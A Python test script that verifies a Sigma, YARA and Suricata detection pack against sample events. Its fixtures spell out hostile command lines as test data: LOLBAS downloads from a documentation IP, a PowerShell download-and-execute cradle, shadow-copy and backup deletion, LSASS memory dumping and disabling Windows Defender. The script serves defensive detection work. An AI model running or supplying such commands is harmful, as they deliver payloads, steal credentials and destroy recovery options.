#!/usr/bin/env python3
"""Verify BASTION Sigma, YARA, and Suricata packs with real engine parsers and fixtures."""

from __future__ import annotations

import re
import sys
from pathlib import Path

import yara
from sigma.collection import SigmaCollection

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT / "integrations"))
from siem_export import FIELD_PROFILES, export_rules  # noqa: E402


def verify_sigma_compilation() -> None:
    sigma_dir = ROOT / "detections" / "sigma"
    rules = SigmaCollection.load_ruleset([str(sigma_dir)])
    assert len(rules.rules) == 13, f"expected 13 Sigma rules, got {len(rules.rules)}"
    for profile in sorted(FIELD_PROFILES):
        exported = export_rules(sigma_dir, profile)
        assert len(exported) == 13
        for item in exported:
            assert item["queries"], f"empty compiled query for {item['title']} ({profile})"
    print(f"[PASS] pySigma compiled 13/13 rules across {len(FIELD_PROFILES)} SIEM profiles ({', '.join(sorted(FIELD_PROFILES))})")


def match_sigma_selection(selection: dict, event: dict) -> bool:
    for raw_key, expected in selection.items():
        parts = raw_key.split("|")
        field = parts[0]
        mods = set(parts[1:])
        val = event.get(field)
        if val is None:
            return False
        sval = str(val).lower()
        targets = expected if isinstance(expected, list) else [expected]
        targets_l = [str(t).lower() for t in targets]

        if "re" in mods:
            if not any(re.search(str(t), str(val)) for t in targets):
                return False
        elif "endswith" in mods:
            if not any(sval.endswith(t) for t in targets_l):
                return False
        elif "contains" in mods and "all" in mods:
            if not all(t in sval for t in targets_l):
                return False
        elif "contains" in mods:
            if not any(t in sval for t in targets_l):
                return False
        else:
            if sval not in targets_l:
                return False
    return True


def any_selection(detection: dict, event: dict) -> bool:
    matched = False
    for name, selection in detection.items():
        if not name.startswith("selection") or not isinstance(selection, dict):
            continue
        if match_sigma_selection(selection, event):
            matched = True
            break
    return matched


def verify_sigma_fixtures() -> None:
    import yaml

    sigma_dir = ROOT / "detections" / "sigma"

    def load_rule(name: str) -> dict:
        return yaml.safe_load((sigma_dir / name).read_text())["detection"]

    # 1. C2 ngrok.exe + renamed chisel via OriginalFileName
    c2 = load_rule("c2-tunneling-tools.yml")
    assert match_sigma_selection(c2["selection_image"], {"Image": r"C:\Users\ops\ngrok.exe"})
    assert match_sigma_selection(c2["selection_original"], {"Image": r"C:\Temp\svch0st.exe", "OriginalFileName": "chisel.exe"})
    assert not match_sigma_selection(c2["selection_image"], {"Image": r"C:\Windows\System32\notepad.exe"})

    # 2. Impair defenses: single vendor net stop + PowerShell DisableRealtimeMonitoring
    impair = load_rule("impair-defenses-disable-security.yml")
    ev_single = {"Image": r"C:\Windows\System32\net.exe", "CommandLine": "net stop windefend"}
    assert match_sigma_selection(impair["selection_service_cmd"], ev_single)
    assert match_sigma_selection(impair["selection_target"], ev_single)
    ev_ps = {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "Set-MpPreference -DisableRealtimeMonitoring $true"}
    assert match_sigma_selection(impair["selection_powershell"], ev_ps)
    ev_benign = {"Image": r"C:\Windows\System32\net.exe", "CommandLine": "net start spooler"}
    assert not (match_sigma_selection(impair["selection_service_cmd"], ev_benign) and match_sigma_selection(impair["selection_target"], ev_benign))

    # 3. Lateral movement
    lat = load_rule("lateral-movement-remote-services.yml")
    assert match_sigma_selection(lat["selection_tools"], {"Image": r"C:\Windows\System32\net.exe", "CommandLine": r"net use \\srv01\admin$"})
    assert not match_sigma_selection(lat["selection_tools"], {"Image": r"C:\Windows\System32\net.exe", "CommandLine": "net user"})

    # 4. Disabler & Exfiltration OriginalFileName rename catch
    disabler = load_rule("defense-evasion-disabler-tools.yml")
    assert match_sigma_selection(disabler["selection_original"], {"Image": r"C:\Temp\update.exe", "OriginalFileName": "GMER.exe"})
    exfil = load_rule("exfiltration-tools.yml")
    assert match_sigma_selection(exfil["selection_original"], {"Image": r"C:\Temp\sync.exe", "OriginalFileName": "rclone.exe"})

    # 5. LOLBAS download/proxy execution: command-line indicators catch renamed
    #    binaries; benign admin usage of the same binaries must not match.
    lolbas = load_rule("lolbas-download-proxy-exec.yml")
    assert match_sigma_selection(lolbas["selection_certutil_download"], {"Image": r"C:\Temp\svch0st.exe", "CommandLine": r"C:\Temp\svch0st.exe -urlcache -split -f http://203.0.113.9/payload.bin C:\Temp\payload.bin"})
    assert match_sigma_selection(lolbas["selection_bitsadmin"], {"Image": r"C:\Windows\System32\bitsadmin.exe", "CommandLine": "bitsadmin /transfer job http://203.0.113.9/p.exe C:\\Temp\\p.exe"})
    assert match_sigma_selection(lolbas["selection_mshta"], {"Image": r"C:\Windows\System32\mshta.exe", "CommandLine": "mshta http://203.0.113.9/a.hta"})
    assert match_sigma_selection(lolbas["selection_mshta_renamed"], {"Image": r"C:\Temp\helper.exe", "OriginalFileName": "mshta.exe", "CommandLine": r"C:\Temp\helper.exe vbscript:Execute(\"CreateObject(\"\"Wscript.Shell\"\").Run \"\"cmd\"\":close\")"})
    assert match_sigma_selection(lolbas["selection_rundll32"], {"Image": r"C:\Windows\System32\rundll32.exe", "CommandLine": "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication\";document.write()"})
    assert match_sigma_selection(lolbas["selection_regsvr32"], {"Image": r"C:\Windows\System32\regsvr32.exe", "CommandLine": "regsvr32 /s /n /u /i:http://203.0.113.9/file.sct scrobj.dll"})
    assert match_sigma_selection(lolbas["selection_msiexec_remote"], {"Image": r"C:\Windows\System32\msiexec.exe", "CommandLine": "msiexec /quiet /i http://203.0.113.9/pkg.msi"})
    ps_ev = {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell -nop -c IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.9/a.ps1')"}
    assert match_sigma_selection(lolbas["ps_download_method"], ps_ev) and match_sigma_selection(lolbas["ps_download_url"], ps_ev)
    assert not match_sigma_selection(lolbas["selection_certutil_download"], {"Image": r"C:\Windows\System32\certutil.exe", "CommandLine": "certutil -hashfile C:\\file.txt SHA256"})
    assert not match_sigma_selection(lolbas["selection_bitsadmin"], {"Image": r"C:\Windows\System32\bitsadmin.exe", "CommandLine": "bitsadmin /info job"})
    ps_benign = {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "powershell -c Get-ChildItem C:\\Reports"}
    assert not (match_sigma_selection(lolbas["ps_download_method"], ps_benign) and match_sigma_selection(lolbas["ps_download_url"], ps_benign))

    # 6. Shadow-copy deletion follows the command line, not the image name.
    shadow = load_rule("shadow-copy-deletion.yml")
    assert any_selection(shadow, {"Image": r"C:\Windows\System32\cmd.exe", "CommandLine": "cmd /c vssadmin delete shadows /all /quiet"})
    assert any_selection(shadow, {"Image": r"C:\Windows\System32\wbem\wmic.exe", "CommandLine": "wmic shadowcopy delete"})
    assert any_selection(shadow, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "Get-CimInstance Win32_ShadowCopy | Remove-CimInstance"})
    assert any_selection(shadow, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "(Get-WmiObject Win32_ShadowCopy).Delete()"})
    assert any_selection(shadow, {"Image": r"C:\Temp\helper.exe", "OriginalFileName": "vssadmin.exe", "CommandLine": r"C:\Temp\helper.exe delete shadows /all"})
    assert any_selection(shadow, {"Image": r"C:\Windows\System32\wbadmin.exe", "CommandLine": "wbadmin delete catalog -quiet"})
    assert any_selection(shadow, {"Image": r"C:\Windows\System32\bcdedit.exe", "CommandLine": "bcdedit /set {default} recoveryenabled no"})
    assert any_selection(shadow, {"Image": r"C:\Windows\System32\diskshadow.exe", "CommandLine": "diskshadow /s C:\\Windows\\Temp\\del.txt"})
    assert not any_selection(shadow, {"Image": r"C:\Windows\System32\vssadmin.exe", "CommandLine": "vssadmin list shadows"})
    assert not any_selection(shadow, {"Image": r"C:\Windows\System32\net.exe", "CommandLine": "net start spooler"})
    assert not any_selection(shadow, {"Image": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe", "CommandLine": "Remove-CimInstance -ClassName Win32_Process"})
    assert not any_selection(shadow, {"Image": r"C:\Windows\System32\bcdedit.exe", "CommandLine": "bcdedit /set {current} recoveryenabled yes"})

    # 7. Canary file is the single-event encryption signal. One extension is only the weak rule.
    canary = load_rule("ransomware-canary-file.yml")
    extension = load_rule("mass-file-modification-encryption.yml")
    assert any_selection(canary, {"TargetFilename": r"C:\Users\ops\Documents\BASTION-CANARY-DO-NOT-ENCRYPT.txt"})
    assert any_selection(canary, {"TargetFilename": r"C:\Users\ops\Documents\CITADEL-CANARY-DO-NOT-ENCRYPT.txt"})
    assert not any_selection(canary, {"TargetFilename": r"C:\Users\ops\Documents\notes.enc"})
    assert any_selection(extension, {"TargetFilename": r"C:\Users\ops\Documents\notes.enc"})
    assert not any_selection(extension, {"TargetFilename": r"C:\Users\ops\Documents\notes.txt"})
    assert not any_selection(extension, {"TargetFilename": r"C:\Users\ops\Documents\BASTION-CANARY-DO-NOT-ENCRYPT.txt"})

    # 8. LSASS access has no image-name exemption. Dump command lines are a second rule.
    lsass = load_rule("lsass-credential-dumping.yml")
    assert any_selection(lsass, {"SourceImage": r"C:\Temp\MsMpEng.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1010"})
    assert any_selection(lsass, {"SourceImage": r"C:\Temp\dump.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1038"})
    assert any_selection(lsass, {"SourceImage": r"C:\Temp\dump.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "CallTrace": r"C:\Windows\System32\comsvcs.dll+0x1a2"})
    assert not any_selection(lsass, {"SourceImage": r"C:\Temp\query.exe", "TargetImage": r"C:\Windows\System32\lsass.exe", "GrantedAccess": "0x1000"})
    dump_cmd = load_rule("lsass-dump-command-line.yml")
    assert any_selection(dump_cmd, {"Image": r"C:\Windows\System32\rundll32.exe", "CommandLine": r"rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 624 C:\Temp\lsass.dmp full"})
    assert any_selection(dump_cmd, {"Image": r"C:\Temp\helper.exe", "CommandLine": r"C:\Temp\helper.exe C:\Windows\System32\comsvcs.dll #24 624 C:\Temp\lsass.dmp full"})
    assert any_selection(dump_cmd, {"Image": r"C:\Temp\procdump64.exe", "CommandLine": "procdump64.exe -accepteula -ma lsass.exe C:\\Temp\\lsass.dmp"})
    assert not any_selection(dump_cmd, {"Image": r"C:\Windows\System32\rundll32.exe", "CommandLine": r"rundll32.exe C:\Windows\System32\comsvcs.dll"})
    assert not any_selection(dump_cmd, {"Image": r"C:\Temp\procdump64.exe", "CommandLine": "procdump64.exe -accepteula notepad.exe"})

    print("[PASS] Sigma positive/negative fixture assertions verified (including ngrok, single-vendor impair, lateral movement, renamed PE, LOLBAS, shadow copy, canary, LSASS)")


def verify_yara() -> None:
    yara_dir = ROOT / "detections" / "yara"
    rules_markers = yara.compile(filepath=str(yara_dir / "ransomware-markers.yar"))
    rules_ext = yara.compile(filepath=str(yara_dir / "ransomware-extended.yar"))

    note_hit = rules_markers.match(data=b"Your files have been encrypted. To recover your files check decrypt.id.")
    assert any(m.rule == "Ransom_Note_Generic_Markers" for m in note_hit)
    assert not rules_markers.match(data=b"Quarterly financial summary Q4 2026.")

    ext_hit = rules_ext.match(data=b"Seus arquivos foram criptografados.")
    assert any(m.rule == "Ransom_Note_Multilingual" for m in ext_hit)
    assert not rules_ext.match(data=b"Normal operational status report.")

    print("[PASS] YARA rules compiled and verified against positive and benign payloads")


def verify_suricata() -> None:
    suri_dir = ROOT / "detections" / "suricata"
    sids = set()
    rule_count = 0
    for p in sorted(suri_dir.glob("*.rules")):
        for line_no, raw in enumerate(p.read_text().splitlines(), 1):
            line = raw.strip()
            if not line or line.startswith("#"):
                continue
            assert line.startswith("alert ") and line.endswith(")"), f"Invalid Suricata syntax at {p.name}:{line_no}"
            m = re.search(r"sid:(\d+);", line)
            assert m, f"Missing sid at {p.name}:{line_no}"
            sid = m.group(1)
            assert sid not in sids, f"Duplicate SID {sid}"
            sids.add(sid)
            assert re.search(r"rev:\d+;", line), f"Missing rev at {p.name}:{line_no}"
            rule_count += 1
    assert rule_count >= 6
    print(f"[PASS] Suricata syntax & unique SID verification passed ({rule_count} rules, SIDs {min(sids)}..{max(sids)})")


def main() -> int:
    verify_sigma_compilation()
    verify_sigma_fixtures()
    verify_yara()
    verify_suricata()
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
